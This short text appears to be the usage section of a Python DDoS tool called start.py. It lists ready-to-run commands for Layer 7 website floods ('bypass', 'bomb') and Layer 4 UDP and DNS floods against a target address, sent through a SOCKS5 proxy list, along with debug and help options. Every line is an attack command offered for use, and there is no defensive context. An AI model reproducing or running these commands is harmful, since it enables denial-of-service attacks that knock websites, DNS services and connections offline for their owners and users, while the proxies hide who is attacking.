**Layer7 (Website):**
python3 start.py bypass https://example.com 5 1000 socks5.txt 100 100
python3 start.py bomb https://example.com 5 50 socks5.txt 100 100

**Layer4 (Server/Home):**
python3 start.py udp 1.1.1.1:53 1 100 socks5.txt 5
python3 start.py dns 1.1.1.1:53 1 100 socks5.txt 5 dns.txt

**Debug Mode (L4/L7):**
python3 start.py bypass https://example.com 5 1000 socks5.txt 100 100 true
python3 start.py udp 1.1.1.1:53 1 100 true

**Tools/Help:**
python3 start.py tools
python3 start.py help